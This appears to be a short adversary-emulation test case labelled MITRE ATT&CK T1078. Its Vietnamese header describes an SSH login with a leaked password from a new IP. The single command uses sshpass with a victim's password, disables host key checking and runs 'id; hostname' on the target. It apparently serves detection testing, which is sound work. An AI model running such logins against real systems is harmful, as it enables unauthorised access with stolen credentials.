# id: T1078-valid-account
# attack: T1078
# tactic: initial-access
# name: Đăng nhập SSH bằng mật khẩu bị lộ (đúng mật khẩu, lần đầu từ IP lạ)
# executor: attacker
sshpass -p "$VICTIM_PASSWORD" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 "victim@$TARGET" 'id; hostname' >/dev/null
